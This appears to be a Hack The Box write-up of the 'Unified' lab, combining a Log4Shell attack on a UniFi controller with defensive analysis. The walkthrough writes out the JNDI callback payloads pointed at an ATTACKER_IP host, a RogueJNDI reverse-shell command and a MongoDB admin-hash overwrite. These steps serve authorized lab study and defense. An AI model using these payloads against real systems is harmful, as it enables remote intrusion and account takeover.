# Hack The Box — Unified Write-up

> **Type:** Web exploitation (Log4Shell) → local database abuse → credential reuse
> **Target:** `10.129.96.149` (HTB lab instance; address changes per session)
> **Status:** Solved
> **Scope:** Authorized HTB lab only
> **Secrets:** Passwords, hashes, and flags are redacted throughout.

## Table of Contents

- [Executive summary](#executive-summary)
- [Attack surface vs attack path](#attack-surface-vs-attack-path)
- [Environment and reconnaissance](#environment-and-reconnaissance)
- [Attack chain](#attack-chain)
- [Walkthrough](#walkthrough)
- [Findings](#findings)
- [Trust boundary violations](#trust-boundary-violations)
- [Credential lifecycle](#credential-lifecycle)
- [Least privilege failure](#least-privilege-failure)
- [Defense in depth](#defense-in-depth)
- [Detection opportunities](#detection-opportunities)
- [Limitations and assumptions](#limitations-and-assumptions)
- [Lessons learned](#lessons-learned)
- [References](#references)

## Executive summary

Unified exposes a UniFi Network controller on port 8443 running version `6.4.54`, which ships a vulnerable version of Log4j. The login endpoint logs the `remember` field before validating it, so a `${jndi:...}` payload in that field produces an outbound JNDI lookup. A RogueJNDI LDAP server returned a Tomcat `BeanFactory` reference, resulting in command execution as the `unifi` service account.

From that shell, a MongoDB instance bound to `127.0.0.1:27117` accepted connections without authentication. Instead of cracking the administrator hash, the hash was **overwritten** with a known value. Logging into the controller with the new password exposed the `mgmt` settings, which store device SSH credentials in plaintext. Those credentials were reused for the host's `root` account.

The notable part of this box is that **no password hash was cracked at any stage**. Every step came from read or write access to application data.

## Attack surface vs attack path

The distinction matters because remediation effort should follow exposure, not just the path that happened to be taken.

**Attack surface (everything externally reachable):**

| Entry point | Exposure | Reachable by |
|---|---|---|
| `22/tcp` SSH | Internet | Anyone (password auth enabled) |
| `8080/tcp` HTTP | Internet | Redirect to 8443 |
| `8443/tcp` UniFi controller | Internet | Unauthenticated API endpoints |
| `8843/tcp`, `8880/tcp` Tomcat guest portal | Internet | Unauthenticated |
| `6789/tcp` UniFi throughput test | Internet | Unauthenticated |
| `27117/tcp` MongoDB | **Loopback only** | Local users / processes |

**Attack path actually used:**

```text
8443 /api/login (remember field)
  → outbound LDAP to attacker
  → Tomcat BeanFactory gadget
  → RCE as unifi
  → loopback MongoDB (no auth)
  → hash overwrite
  → controller admin session
  → mgmt settings (plaintext SSH credentials)
  → root over 22/tcp
```

Two observations follow. First, the loopback database was **not** part of the external attack surface, yet it was the decisive step — it was reachable only *after* the first boundary was crossed. Second, the root cause of the final step (`22/tcp` with password authentication and a reused secret) was exposed the whole time and did not require any vulnerability at all.

## Environment and reconnaissance

```bash
nmap -p- --min-rate 5000 -T4 -oN unified_full.txt TARGET
nmap -p22,6789,8080,8443,8843,8880 -sC -sV -oN unified_sv.txt TARGET
```

| Port | Service | Notes |
|---|---|---|
| 22 | OpenSSH 8.2p1 (Ubuntu) | Later used for root access |
| 6789 | UniFi throughput test | Missed by the first scan (see limitations) |
| 8080 | HTTP | Redirects to `8443/manage` |
| 8443 | HTTPS | UniFi Network `6.4.54` |
| 8843 | HTTPS (Tomcat) | Guest portal |
| 8880 | HTTP (Tomcat) | Guest portal |

**Evidence — version disclosure without authentication:**

```bash
curl -k -s https://TARGET:8443/status
```

```json
{"meta":{"rc":"ok","up":true,"server_version":"6.4.54","uuid":"..."},"data":[]}
```

`6.4.54` bundles Log4j `2.13.3`, inside the Log4Shell range (`2.0-beta9` to `2.14.1`).

## Attack chain

```mermaid
flowchart LR
    A[Attacker] -->|"POST /api/login - remember field"| B[UniFi Controller 6.4.54]
    B -->|"JNDI lookup - outbound LDAP"| C[RogueJNDI :1389]
    C -->|"Tomcat BeanFactory reference"| B
    B -->|"RCE"| D[Shell as unifi]
    D -->|"loopback only"| E[(MongoDB 27117 - no auth)]
    E -->|"hash overwrite"| F[Controller admin session]
    F -->|"mgmt settings"| G[Plaintext SSH credentials]
    G -->|"credential reuse"| H[root on host]
```

| Stage | Evidence | Result |
|---|---|---|
| Recon | Nmap `-p-` + `-sV` scan | Exposed services identified |
| Version disclosure | `/status` JSON | `6.4.54` confirmed |
| Vulnerability validation | `tcpdump` capture of inbound SYN on port 389 | JNDI lookup confirmed |
| Exploitation | RogueJNDI `o=tomcat` + login trigger | Reverse shell as `unifi` |
| Database access | `mongod` process arguments, `mongo` query | Admin hashes retrieved |
| Account takeover | `WriteResult` with `nModified: 1` | Controller admin session |
| Credential discovery | `mgmt` settings JSON | SSH username and password |
| Final access | `id` over SSH | `uid=0(root)` |

## Walkthrough

### 1. Validate the vulnerability before exploiting it

A version match is not proof of reachability. The injection point was confirmed with an out-of-band callback.

```bash
sudo tcpdump -i tun0 -n port 389
```

```bash
curl -k -s -X POST https://TARGET:8443/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"x","password":"x","remember":"${jndi:ldap://ATTACKER_IP:389/x}"}'
```

**Observed:**

```text
API response: {"meta":{"rc":"error","msg":"api.err.InvalidPayload"},"data":[]}
tcpdump:      IP TARGET.47696 > ATTACKER_IP.389: Flags [S], seq ...
```

The API rejected the payload, but the lookup had already fired. This confirmed that logging happens **before** validation.

Only the `remember` field triggered a callback. `username` and `password` are filtered before logging.

### 2. Command execution

```bash
java -jar RogueJndi-1.1.jar \
  --hostname ATTACKER_IP \
  --command 'bash -c {echo,<BASE64>}|{base64,-d}|{bash,-i}'
```

```bash
curl -k -s -X POST https://TARGET:8443/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"x","password":"x","remember":"${jndi:ldap://ATTACKER_IP:1389/o=tomcat}"}'
```

**Observed:** `unifi@unified:/usr/lib/unifi$`

**Why the payload looks unusual:** the Tomcat gadget ends in `Runtime.getRuntime().exec(String)`, which does not go through a shell and splits on whitespace. Any command containing `>`, `|`, or quotes breaks silently. The workaround is to base64-encode the script and let bash brace expansion rebuild the pipeline as a single argument:

```text
bash -c {echo,<BASE64>}|{base64,-d}|{bash,-i}
```

### 3. Local database enumeration

```bash
ps aux | grep mongod
```

```text
bin/mongod --dbpath /usr/lib/unifi/data/db --port 27117 \
           --unixSocketPrefix /usr/lib/unifi/run --bind_ip 127.0.0.1
```

```bash
mongo --port 27117 ace --quiet --eval \
  'db.admin.find({}, {name:1, email:1, x_shadow:1}).pretty()'
```

**Observed:** five administrator records, each with a SHA-512 crypt hash (`$6$`).

### 4. Overwrite instead of crack

```bash
openssl passwd -6 -salt <salt> '<new-password>'
```

```bash
mongo --port 27117 ace --quiet --eval \
  'db.admin.update({name:"administrator"},{$set:{x_shadow:"<NEW_HASH>"}})'
```

**Observed:**

```text
WriteResult({ "nMatched" : 1, "nUpserted" : 0, "nModified" : 1 })
```

`$set` was used deliberately: it modifies a single field and leaves the rest of the document (UI settings, preferences) intact.

### 5. Controller access and plaintext credentials

```bash
curl -k -s -c cookies.txt -X POST https://TARGET:8443/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"administrator","password":"<redacted>","remember":true}'
```

```json
{"meta":{"rc":"ok"},"data":[]}
```

```bash
curl -k -s -b cookies.txt https://TARGET:8443/api/s/default/rest/setting
```

**Observed (redacted):**

```json
"x_ssh_username": "root",
"x_ssh_password": "<redacted>",
"x_ssh_keys": []
```

### 6. Root

The same credentials were valid for SSH on port 22.

```bash
ssh root@TARGET
id
```

```text
uid=0(root) gid=0(root) groups=0(root)
```

## Findings

| # | Finding | Severity |
|---|---|---|
| 1 | Log4Shell (CVE-2021-44228) in the controller login flow | Critical |
| 2 | MongoDB reachable without authentication on loopback | High |
| 3 | Device SSH credentials stored in plaintext in application settings | High |
| 4 | Credential reuse between application config and OS root account | Critical |
| 5 | Password-based root SSH login enabled | High |
| 6 | Version disclosure via unauthenticated `/status` endpoint | Low |

## Trust boundary violations

The environment had three distinct trust boundaries:

| Boundary | Intended isolation | What actually happened |
|---|---|---|
| Internet → Application | Unauthenticated users cannot execute code | Broken via Log4Shell |
| Application → Database | Only the service should read/write its own data | The shell inherited the service identity and had full read/write access |
| Application → Operating system | Application compromise should not equal host compromise | Plaintext root credentials turned app admin into OS root |

Each boundary was crossed **without exploiting a second vulnerability**. The same identity (`unifi`) that ran the application also owned the database and could read the configuration holding root's password. Isolation existed on paper (loopback binding, separate services) but not in terms of identity.

## Credential lifecycle

| Phase | Observation |
|---|---|
| **Creation** | Administrator password generated by the application; root password generated by the OS. Both stored as reusable secrets. |
| **Storage** | Admin password: SHA-512 crypt hash in MongoDB. Root password: **plaintext** in the controller settings. |
| **Access** | Hash readable and writable by the `unifi` account. Plaintext readable by any controller admin. |
| **Reuse** | The same root password was valid for the host's SSH service. |
| **Rotation** | No evidence of rotation; the stored secret remained valid for the lifetime of the instance. |
| **Post-compromise** | Hash was modified (integrity impact), meaning password changes alone would not have detected the intrusion. |

The critical failure is at **storage + reuse**: a secret that should have been single-purpose (device adoption) was also the host's root credential, and it was stored in a format that the application itself could read.

## Least privilege failure

- `mongod` ran as `unifi`, the same account that served the web application. Compromising the web process therefore granted database ownership.
- The database had **no authentication**, so "ownership" was the only control.
- The `unifi` account could read the controller settings file that contained root's SSH password.
- Root SSH with password authentication was enabled, so a leaked password was directly usable.
- No separation between "service account that runs the app" and "account that administers the appliance".

The chain worked because each component's privileges were broader than its function required.

## Defense in depth

Fixing Log4j alone would have stopped *this* path but left the rest intact:

| Layer | Control | Effect on this chain |
|---|---|---|
| Application | Patch Log4j, block `${jndi:` patterns | Breaks stage 1 |
| Network | Egress filtering on 389/636/1099/1389 | Breaks the callback even if unpatched |
| Database | Authentication + separate service account | Prevents hash overwrite |
| Data integrity | Audit writes to the `admin` collection | Detects stage 4 |
| Secrets | Encrypted store or vault, no plaintext | Removes stage 5 |
| Identity | Key-based SSH, no root login, unique per-purpose secrets | Removes stage 6 |
| Monitoring | Alert on outbound LDAP and on new root logins | Detects stages 1 and 6 |

A single control failing should not result in full compromise. Here, three independent controls were missing at the same time.

## Detection opportunities

| Stage | Telemetry | Signal |
|---|---|---|
| JNDI lookup | Firewall / proxy / DNS logs | Outbound LDAP from an application server |
| Payload delivery | HTTP request body logging | `${jndi:` substring in any field |
| Gadget retrieval | Network flow to attacker host on 1389 | Unusual outbound port from the controller |
| Hash overwrite | MongoDB audit / oplog | Update to `ace.admin.x_shadow` |
| Admin login | Controller auth logs | Login from unexpected source |
| Credential read | API access logs | `GET /api/s/default/rest/setting` by a new session |
| Root login | `auth.log` / SSH logs | `Accepted password for root` from the app host |

## Limitations and assumptions

- **Single target, no internal network.** No pivoting or lateral movement was evaluated.
- **Hash overwrite was used instead of cracking.** The original administrator password was never recovered, so the strength of that password is unknown.
- **`6789/tcp` was initially reported as filtered.** An aggressive `-p-` scan with `--min-rate 5000` hit the retransmission cap; a plain `-T4` rescan showed it open. "Filtered" in that first output was an artifact, not a firewall.
- **Version-to-vulnerability mapping is a hypothesis until validated.** The callback test, not the version string, is the evidence.
- **No source code or vendor advisory review** was performed; findings are based on observed behavior only.
- **Impact was not fully explored.** With root access, persistence, data exfiltration, and lateral movement were all possible but out of scope for this lab.
- **The instance is ephemeral.** Addresses, session identifiers, and secrets change on reset.

## Lessons learned

1. **Test every input, not the obvious one.** Username and password were filtered; `remember` was not. Field names do not indicate where logging happens.
2. **Confirm before exploiting.** The `tcpdump` callback cost two minutes and removed all guesswork about reachability.
3. **Understand the execution primitive.** `Runtime.exec(String)` is not a shell. Knowing that constraint is the difference between a payload that works and one that fails silently.
4. **Write access beats cracking.** A hash in a writable database is not a barrier; it is an editable field.
5. **Aggressive scans lie.** High `--min-rate` values produce false negatives. Treat "filtered" as unknown, not closed.
6. **Compromise depth is decided by identity design.** The application, the database, and the OS shared one identity — so one foothold became full control.

## References

- NVD — CVE-2021-44228: https://nvd.nist.gov/vuln/detail/CVE-2021-44228
- Apache Log4j Security Vulnerabilities: https://logging.apache.org/log4j/2.x/security.html
- CISA Known Exploited Vulnerabilities Catalog: https://www.cisa.gov/known-exploited-vulnerabilities-catalog
- RogueJNDI (JNDI exploitation server): https://github.com/veracode-research/rogue-jndi
- MongoDB Security Checklist: https://www.mongodb.com/docs/manual/administration/security-checklist/
- MITRE ATT&CK — Exploitation of Remote Services (T1210): https://attack.mitre.org/techniques/T1210/
- MITRE ATT&CK — Unsecured Credentials (T1552): https://attack.mitre.org/techniques/T1552/
